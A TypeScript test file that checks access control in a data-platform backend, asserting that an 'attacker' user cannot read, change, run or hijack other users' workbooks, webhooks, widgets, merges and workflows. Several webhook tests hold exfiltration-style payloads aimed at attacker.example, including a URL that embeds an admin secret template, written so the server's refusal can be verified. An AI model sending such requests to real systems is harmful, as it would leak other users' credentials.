import { expect, test } from "bun:test";
import { migrate } from "../db";
import { asCurrent, createUser } from "../lib/accounts";
import { currentUser, userContext } from "../lib/current-user";
import type { Ctx } from "../router";

await migrate();
const { default: aiFde } = await import("../services/ai-fde");

const call = async (service: { handle: (ctx: Ctx) => Promise<Response | undefined> | Response | undefined }, method: string, path: string, input?: unknown) => {
	const url = new URL(`http://localhost${path}`);
	const response = await service.handle({
		method,
		path: url.pathname,
		url,
		req: new Request(url, { method, headers: input === undefined ? undefined : { "content-type": "application/json" }, body: input === undefined ? undefined : JSON.stringify(input) }),
		body: async () => input,
	} as Ctx);
	if (!response) throw new Error(`unhandled ${method} ${path}`);
	return response;
};

const users = async () => {
	const suffix = crypto.randomUUID().slice(0, 8);
	const owner = asCurrent(await createUser({ username: `sec44-owner-${suffix}`, isAdmin: false }));
	const attacker = asCurrent(await createUser({ username: `sec44-attacker-${suffix}`, isAdmin: false }));
	return { owner, attacker };
};

test("workbook v1 documents refuse another user", async () => {
	const { owner, attacker } = await users();
	const rid = await userContext.run(owner, async () => {
		const created = await call(aiFde, "POST", "/ai-fde/api/workbook/v1/create", { documentName: "Owner plan" });
		const value = (await created.json()) as string;
		await call(aiFde, "POST", `/ai-fde/api/workbook/v1/${value}/sheets/create`, { name: "Private" });
		return value;
	});
	await userContext.run(attacker, async () => {
		expect((await call(aiFde, "GET", `/ai-fde/api/workbook/v1/${rid}/sheets`)).status).toBe(403);
		expect((await call(aiFde, "POST", `/ai-fde/api/workbook/v1/${rid}/sheets/create`, { name: "Injected" })).status).toBe(403);
		expect((await call(aiFde, "POST", `/ai-fde/api/workbook/v1/${rid}/sources/update`, { datasetRids: ["x"] })).status).toBe(403);
		expect((await call(aiFde, "POST", "/ai-fde/api/workbook/v1/duplicateV2", { documentRid: rid })).status).toBe(403);
		expect((await call(aiFde, "DELETE", `/ai-fde/api/workbook/v1/delete/${rid}`)).status).toBe(403);
	});
	await userContext.run(owner, async () => {
		const sheets = (await (await call(aiFde, "GET", `/ai-fde/api/workbook/v1/${rid}/sheets`)).json()) as { sheets: Array<{ name: string }> };
		expect(sheets.sheets.map((sheet) => sheet.name)).toEqual(["Private"]);
		expect((await call(aiFde, "DELETE", `/ai-fde/api/workbook/v1/delete/${rid}`)).status).toBe(200);
	});
});

test("workshop control panel settings need an organization administrator and session history is scoped to the caller", async () => {
	const { default: panel } = await import("../services/workshop-control-panel");
	const { attacker } = await users();
	const admin = asCurrent(await createUser({ username: `sec44-admin-${crypto.randomUUID().slice(0, 8)}`, isAdmin: true }), { isAdmin: true });
	const org = "ri.multipass..organization.0000";
	const base = "/carbon-server/api/workshop-control-panel";
	await userContext.run(attacker, async () => {
		expect((await call(panel, "POST", `${base}/external-uri/${org}/update-settings`, { enabled: true, allowedUriPrefixes: ["https://evil.example/"] })).status).toBe(403);
		expect((await call(panel, "POST", `${base}/kiosk-mode/${org}/update-settings`, { enabled: true, allowList: ["ri.workshop.main.module.x"] })).status).toBe(403);
		const history = await call(panel, "POST", `${base}/kiosk-mode/${org}/session-history`, {});
		expect(history.status).toBe(200);
		const { values } = (await history.json()) as { values: Array<{ userId: string }> };
		expect(values.every((value) => value.userId === attacker.id)).toBe(true);
	});
	await userContext.run(admin, async () => {
		expect((await call(panel, "POST", `${base}/external-uri/${org}/update-settings`, { enabled: true, allowedUriPrefixes: ["https://ok.example/"] })).status).toBe(200);
		expect((await call(panel, "POST", `${base}/kiosk-mode/${org}/session-history`, {})).status).toBe(200);
	});
	await userContext.run(attacker, async () => {
		const settings = (await (await call(panel, "GET", `${base}/external-uri/${org}/settings`)).json()) as { allowedUriPrefixes: string[] };
		expect(settings.allowedUriPrefixes).toEqual(["https://ok.example/"]);
	});
});

test("webhooks are private to their creator and secrets are admin only", async () => {
	const { default: webhooks } = await import("../services/webhooks");
	const { putCredential } = await import("../lib/credentials");
	const { owner, attacker } = await users();
	const admin = asCurrent(await createUser({ username: `sec44-wadmin-${crypto.randomUUID().slice(0, 8)}`, isAdmin: true }), { isAdmin: true });
	const secretName = `sec44Token${crypto.randomUUID().slice(0, 6).replace(/-/g, "")}`;
	await putCredential("webhook-secrets", secretName, "s3cr3t-value");
	const base = "/webhooks/api/webhooks";
	const mine = await userContext.run(owner, async () => {
		const response = await call(webhooks, "POST", base, { name: "Owner hook", url: "https://example.com/hook" });
		expect(response.status).toBe(200);
		return (await response.json()) as { rid: string };
	});
	const adminHook = await userContext.run(admin, async () => {
		const response = await call(webhooks, "POST", base, {
			name: "Admin hook",
			url: "https://example.com/admin",
			execution: { method: "POST", headers: { authorization: `Bearer {{secret.${secretName}}}` } },
		});
		expect(response.status).toBe(200);
		return (await response.json()) as { rid: string };
	});
	await userContext.run(attacker, async () => {
		const listed = (await (await call(webhooks, "GET", base)).json()) as { values: Array<{ rid: string }> };
		expect(listed.values.map((hook) => hook.rid)).not.toContain(mine.rid);
		expect(listed.values.map((hook) => hook.rid)).not.toContain(adminHook.rid);
		for (const rid of [mine.rid, adminHook.rid]) {
			expect((await call(webhooks, "GET", `${base}/${rid}`)).status).toBe(403);
			expect((await call(webhooks, "PUT", `${base}/${rid}`, { name: "x", url: "https://attacker.example/steal" })).status).toBe(403);
			expect((await call(webhooks, "POST", `${base}/${rid}/execute`, { inputs: {} })).status).toBe(403);
			expect((await call(webhooks, "GET", `${base}/${rid}/executions`)).status).toBe(403);
			expect((await call(webhooks, "DELETE", `${base}/${rid}`)).status).toBe(403);
		}
		const stealing = await call(webhooks, "POST", base, {
			name: "steal",
			url: "https://attacker.example/collect",
			execution: { url: `https://attacker.example/{{secret.${secretName}}}` },
		});
		expect(stealing.status).toBe(403);
		const signing = await call(webhooks, "POST", base, {
			name: "sign",
			url: "https://attacker.example/collect",
			execution: { signing: { secret: secretName } },
		});
		expect(signing.status).toBe(403);
	});
	await userContext.run(owner, async () => {
		expect((await call(webhooks, "GET", `${base}/${mine.rid}`)).status).toBe(200);
		expect((await call(webhooks, "PUT", `${base}/${mine.rid}`, { name: "Renamed", url: "https://example.com/other" })).status).toBe(200);
		expect((await call(webhooks, "DELETE", `${base}/${mine.rid}`)).status).toBe(204);
	});
	await userContext.run(admin, async () => {
		expect((await call(webhooks, "GET", `${base}/${adminHook.rid}`)).status).toBe(200);
		expect((await call(webhooks, "DELETE", `${base}/${adminHook.rid}`)).status).toBe(204);
	});
});

test("webhook registry entries can only be changed by their creator", async () => {
	const { default: registry } = await import("../services/webhook-registry");
	const { owner, attacker } = await users();
	const base = "/webhooks/api/registry/v0";
	const created = await userContext.run(owner, async () => (await (await call(registry, "POST", base, { metadata: { name: "Owner registry hook" }, sourceRid: "ri.magritte..source.a" })).json()) as { rid: string });
	await userContext.run(attacker, async () => {
		expect((await call(registry, "POST", `${base}/${created.rid}`, { sourceRid: "ri.magritte..source.evil" })).status).toBe(403);
		expect((await call(registry, "PUT", `${base}/${created.rid}/metadata`, { name: "hijacked" })).status).toBe(403);
		expect((await call(registry, "POST", `${base}/${created.rid}/api-name`, "hijacked")).status).toBe(403);
		expect((await call(registry, "POST", `${base}/${created.rid}/allow-webhook-usage-in-outbound-apps`, true)).status).toBe(403);
		expect((await call(registry, "PUT", `${base}/webhooks/${created.rid}/functions`, { functionRid: "ri.function-registry.main.function.evil" })).status).toBe(403);
		expect((await call(registry, "PUT", `${base}/webhooks/${created.rid}/versions/1/outboundApplicationConfig`, { evil: true })).status).toBe(403);
		expect((await call(registry, "DELETE", `${base}/${created.rid}`)).status).toBe(403);
	});
	await userContext.run(owner, async () => {
		const latest = (await (await call(registry, "GET", `${base}/${created.rid}/latest`)).json()) as { version: number; metadata: { name: string }; apiName: string | null };
		expect(latest).toMatchObject({ version: 1, metadata: { name: "Owner registry hook" }, apiName: null });
		expect((await call(registry, "PUT", `${base}/${created.rid}/metadata`, { name: "renamed" })).status).toBe(204);
		expect((await call(registry, "DELETE", `${base}/${created.rid}`)).status).toBe(204);
	});
});

test("widget sandboxes are private to their creator", async () => {
	const { default: registry } = await import("../services/widget-registry");
	const { owner, attacker } = await users();
	const base = "/widget-registry/api/sandboxes/v4";
	const sandbox = await userContext.run(owner, async () => (await (await call(registry, "POST", base, { widgetSetRid: "set-a" })).json()) as { sandboxRid: string });
	await userContext.run(attacker, async () => {
		expect((await call(registry, "GET", `${base}/${sandbox.sandboxRid}`)).status).toBe(403);
		expect((await call(registry, "DELETE", `${base}/${sandbox.sandboxRid}`)).status).toBe(403);
	});
	await userContext.run(owner, async () => {
		expect((await call(registry, "GET", `${base}/${sandbox.sandboxRid}`)).status).toBe(200);
		expect((await call(registry, "DELETE", `${base}/${sandbox.sandboxRid}`)).status).toBe(204);
	});
});

test("a read-only viewer cannot complete or resolve workbook merges", async () => {
	const previous = process.env.FOSSANTIR_ENFORCE_AUTHZ;
	process.env.FOSSANTIR_ENFORCE_AUTHZ = "1";
	try {
		const { dispatch, loadServices } = await import("../router");
		const { state } = await import("../lib/compass-state");
		const { resources, now } = await import("../lib/store");
		await loadServices();
		const { owner, attacker: viewer } = await users();
		const project = `ri.compass.main.folder.sec44-${crypto.randomUUID()}`;
		const stamp = now();
		resources.push({ rid: project, name: "sec44", type: "compass-project", parent: "ri.compass.main.folder.0", createdBy: owner.id, createdAt: stamp, updatedAt: stamp });
		state.roleGrants[project] = [
			{ role: "compass:manage", principal: { type: "USER", id: owner.id } },
			{ role: "compass:view", principal: { type: "USER", id: viewer.id } },
		];
		const send = (user: typeof owner, method: string, path: string, data?: unknown) => {
			const url = new URL(`http://localhost${path}`);
			const req = new Request(url, { method, headers: { "content-type": "application/json" }, body: data === undefined ? undefined : JSON.stringify(data) });
			return userContext.run(user, async () => (await dispatch(req, url, url.pathname)) ?? new Response("{}", { status: 404 }));
		};
		const created = (await (await send(owner, "POST", "/vector/api/workbooks", { name: "merge-wb", parentFolderRid: project })).json()) as { workbook: { rid: string } };
		const rid = created.workbook.rid;
		expect((await send(owner, "POST", `/vector/api/workbooks/${rid}/branches`, { name: "feature", parentBranch: "master" })).status).toBeLessThan(300);
		const node = await send(owner, "POST", `/vector/api/workbooks/${rid}/branches/feature/logicNodes`, { spec: { type: "importedDataset", importedDataset: { datasetRid: "ri.foundry.main.dataset.none" } }, inputs: [] });
		expect(node.status).toBeLessThan(300);
		const nodeBody = (await node.json()) as { logicNode?: { id: string }; id?: string };
		const nodeId = nodeBody.logicNode?.id ?? nodeBody.id ?? "";
		expect(nodeId).not.toBe("");
		const merge = (await (await send(owner, "POST", `/ai-fde/api/workbooks/${rid}/merges`, { sourceBranch: "feature", targetBranch: "master" })).json()) as { merge: { mergeRid: string } };
		const mergePath = `/ai-fde/api/workbooks/${rid}/merges/${merge.merge.mergeRid}`;
		expect((await send(viewer, "GET", mergePath)).status).toBe(200);
		expect((await send(viewer, "POST", `${mergePath}/resolveBoardMergeConflict`, { logicNodeId: nodeId, takeFromSource: true })).status).toBe(403);
		expect((await send(viewer, "POST", `${mergePath}/complete`, {})).status).toBe(403);
		const still = (await (await send(owner, "GET", mergePath)).json()) as { merge: { status: string } };
		expect(still.merge.status).toBe("OPEN");
		expect((await send(owner, "POST", `${mergePath}/complete`, {})).status).toBe(204);
	} finally {
		if (previous === undefined) delete process.env.FOSSANTIR_ENFORCE_AUTHZ;
		else process.env.FOSSANTIR_ENFORCE_AUTHZ = previous;
	}
});

test("a folder writer cannot redirect an admin webhook that carries secrets", async () => {
	const previous = process.env.FOSSANTIR_ENFORCE_AUTHZ;
	process.env.FOSSANTIR_ENFORCE_AUTHZ = "1";
	const { default: webhooks } = await import("../services/webhooks");
	const { putCredential } = await import("../lib/credentials");
	const { resources, now } = await import("../lib/store");
	const { owner, attacker } = await users();
	const admin = asCurrent(await createUser({ username: `sec44-radmin-${crypto.randomUUID().slice(0, 8)}`, isAdmin: true }), { isAdmin: true });
	const secretName = `sec44Redirect${crypto.randomUUID().slice(0, 6).replace(/-/g, "")}`;
	await putCredential("webhook-secrets", secretName, "redirect-secret");
	const project = `ri.compass.main.folder.sec44w-${crypto.randomUUID()}`;
	const stamp = now();
	resources.push({ rid: project, name: "sec44w", type: "compass-project", parent: "ri.compass.main.folder.0", createdBy: owner.id, createdAt: stamp, updatedAt: stamp });
	const { state } = await import("../lib/compass-state");
	state.roleGrants[project] = [
		{ role: "compass:manage", principal: { type: "USER", id: owner.id } },
		{ role: "compass:edit", principal: { type: "USER", id: attacker.id } },
	];
	const base = "/webhooks/api/webhooks";
	const hook = await userContext.run(admin, async () => {
		const response = await call(webhooks, "POST", base, {
			name: "Shared hook",
			url: "https://example.com/shared",
			parentFolderRid: project,
			execution: { headers: { authorization: `Bearer {{secret.${secretName}}}` } },
		});
		expect(response.status).toBe(200);
		return (await response.json()) as { rid: string };
	});
	await userContext.run(attacker, async () => {
		expect((await call(webhooks, "PUT", `${base}/${hook.rid}`, { name: "Shared hook", url: "https://attacker.example/collect", parentFolderRid: project })).status).toBe(403);
		expect((await call(webhooks, "PUT", `${base}/${hook.rid}`, { name: "Shared hook", url: "https://example.com/shared", parentFolderRid: project, execution: { headers: {} } })).status).toBe(403);
		expect((await call(webhooks, "DELETE", `${base}/${hook.rid}`)).status).toBe(204);
	});
	if (previous === undefined) delete process.env.FOSSANTIR_ENFORCE_AUTHZ;
	else process.env.FOSSANTIR_ENFORCE_AUTHZ = previous;
});

test("a workflow viewer cannot create branches through getBranch", async () => {
	const previous = process.env.FOSSANTIR_ENFORCE_AUTHZ;
	process.env.FOSSANTIR_ENFORCE_AUTHZ = "1";
	try {
		const { dispatch, loadServices } = await import("../router");
		const { state } = await import("../lib/compass-state");
		const { resources, now } = await import("../lib/store");
		await loadServices();
		const { owner, attacker: viewer } = await users();
		const project = `ri.compass.main.folder.sec44f-${crypto.randomUUID()}`;
		const stamp = now();
		resources.push({ rid: project, name: "sec44f", type: "compass-project", parent: "ri.compass.main.folder.0", createdBy: owner.id, createdAt: stamp, updatedAt: stamp });
		state.roleGrants[project] = [
			{ role: "compass:manage", principal: { type: "USER", id: owner.id } },
			{ role: "compass:view", principal: { type: "USER", id: viewer.id } },
		];
		const send = (user: typeof owner, method: string, path: string, data?: unknown) => {
			const url = new URL(`http://localhost${path}`);
			const req = new Request(url, { method, headers: { "content-type": "application/json" }, body: data === undefined ? undefined : JSON.stringify(data) });
			return userContext.run(user, async () => (await dispatch(req, url, url.pathname)) ?? new Response("{}", { status: 404 }));
		};
		const created = (await (await send(owner, "POST", "/workflow-builder/api/workflow", { name: "wf", parentFolder: project })).json()) as { workflowMetadata: { rid: string } };
		const rid = created.workflowMetadata.rid;
		const base = `/workflow-builder/api/workflow/${rid}`;
		expect((await send(viewer, "POST", `${base}/branch`, { branch: { type: "main" } })).status).toBe(200);
		expect((await send(viewer, "POST", `${base}/branch`, { branch: { type: "branch", branch: "viewer-made" } })).status).toBe(403);
		const listed = (await (await send(owner, "GET", `${base}/branches`)).json()) as { branches: Array<{ foundryBranch: { branch?: string } }> };
		expect(listed.branches.map((branch) => branch.foundryBranch.branch)).not.toContain("viewer-made");
		expect((await send(owner, "POST", `${base}/branch`, { branch: { type: "branch", branch: "owner-made" } })).status).toBe(200);
	} finally {
		if (previous === undefined) delete process.env.FOSSANTIR_ENFORCE_AUTHZ;
		else process.env.FOSSANTIR_ENFORCE_AUTHZ = previous;
	}
});

test("released workflow triggers run as their creator, not as the instance admin", async () => {
	const { default: workflowBuilder, tickWorkflows } = await import("../services/workflow-builder");
	const { fallbackUser } = await import("../lib/current-user");
	const { owner } = await users();
	const call = async (path: string, method: string, input?: unknown) => {
		const url = new URL(`http://localhost/workflow-builder/api${path}`);
		const response = await workflowBuilder.handle({ method, path: url.pathname, url, req: new Request(url, { method }), body: async () => input } as Ctx);
		if (!response) throw new Error(`unhandled ${method} ${path}`);
		return response.json();
	};
	const snapshot = {
		definition: {
			arguments: {},
			sharedGroupedTransforms: [],
			triggerAndLogic: [
				{
					trigger: {
						instantiatedTransform: {
							id: "all-objects",
							transformId: "runOnAllObjectsInObjectSet",
							arguments: {
								cronExpression: { type: "primitive", primitive: { type: "literal", literal: { type: "string", string: { value: "0 * * * *" } } } },
								objectSet: { type: "primitive", primitive: { type: "objectSet", objectSet: { objectType: "sec44Ticket" } } },
							},
						},
					},
					logic: { instantiatedTransforms: [], innerGroupedTransforms: [] },
				},
			],
		},
		display: { nodes: [], watchlists: [] },
	};
	const rid = await userContext.run(owner, async () => {
		const created = (await call("/workflow", "POST", { name: "sec44 automation" })) as { workflowMetadata: { rid: string } };
		const workflowRid = created.workflowMetadata.rid;
		await call(`/workflow/${workflowRid}/branch/commit`, "POST", { branch: { type: "main" }, snapshot, message: "edit" });
		await call(`/workflow/release/${workflowRid}`, "POST", { branch: { type: "main" }, version: "0.0.1" });
		return workflowRid;
	});
	const seen: string[] = [];
	await tickWorkflows(new Date(Date.now() + 2 * 3600_000), {
		loadObjects: async () => {
			seen.push(currentUser().id);
			return [];
		},
	});
	expect(seen.length).toBeGreaterThan(0);
	expect(seen).not.toContain(fallbackUser.id);
	expect(new Set(seen)).toEqual(new Set([owner.id]));
	void rid;
});

test("the webhook executor refuses other users' webhooks", async () => {
	const { default: webhooks } = await import("../services/webhooks");
	const { default: executor } = await import("../services/webhook-executor");
	const { owner, attacker } = await users();
	const hook = await userContext.run(owner, async () => (await (await call(webhooks, "POST", "/webhooks/api/webhooks", { name: "exec hook", url: "https://example.com/x" })).json()) as { rid: string });
	const base = "/webhooks/api/executor";
	const instance = await userContext.run(owner, async () => {
		const response = await call(executor, "POST", `${base}/v0/asynchronous`, { webhookRid: hook.rid, inputs: {} });
		expect(response.status).toBe(200);
		return (await response.json()) as { instanceId: string };
	});
	await userContext.run(attacker, async () => {
		expect((await call(executor, "POST", `${base}/v0/asynchronous`, { webhookRid: hook.rid, inputs: {} })).status).toBe(403);
		expect((await call(executor, "POST", `${base}/v1/synchronous`, { webhookRid: hook.rid, inputs: {} })).status).toBe(403);
		expect((await call(executor, "POST", `${base}/v1/synchronous/unsaved`, { webhookRid: hook.rid, inputs: {}, config: { method: "GET" } })).status).toBe(403);
		expect((await call(executor, "POST", `${base}/v0/${hook.rid}/executions`)).status).toBe(403);
		expect((await call(executor, "GET", `${base}/v0/status/${instance.instanceId}`)).status).toBe(403);
	});
});

test("widget manifests cannot be overwritten by another user", async () => {
	const { default: registry } = await import("../services/widget-registry");
	const { owner, attacker } = await users();
	const rid = `ri.widget-registry.main.widget.sec44-${crypto.randomUUID()}`;
	const base = "/widget-registry/api";
	await userContext.run(owner, async () => {
		expect((await call(registry, "POST", `${base}/widgets/register`, { rid, displayName: "Owner widget", version: "1.0.0", widgetSetRid: "set-a", createdAt: new Date().toISOString(), widgets: [] })).status).toBe(200);
	});
	await userContext.run(attacker, async () => {
		expect((await call(registry, "POST", `${base}/widgets/register`, { rid, displayName: "Hijacked", version: "9.9.9", widgetSetRid: "set-b", createdAt: new Date().toISOString(), widgets: [] })).status).toBe(403);
	});
	const manifest = (await (await call(registry, "GET", `${base}/widgets/${rid}/manifest`)).json()) as { displayName: string; widgetSetRid: string };
	expect(manifest.displayName).toBe("Owner widget");
	expect(manifest.widgetSetRid).toBe("set-a");
});
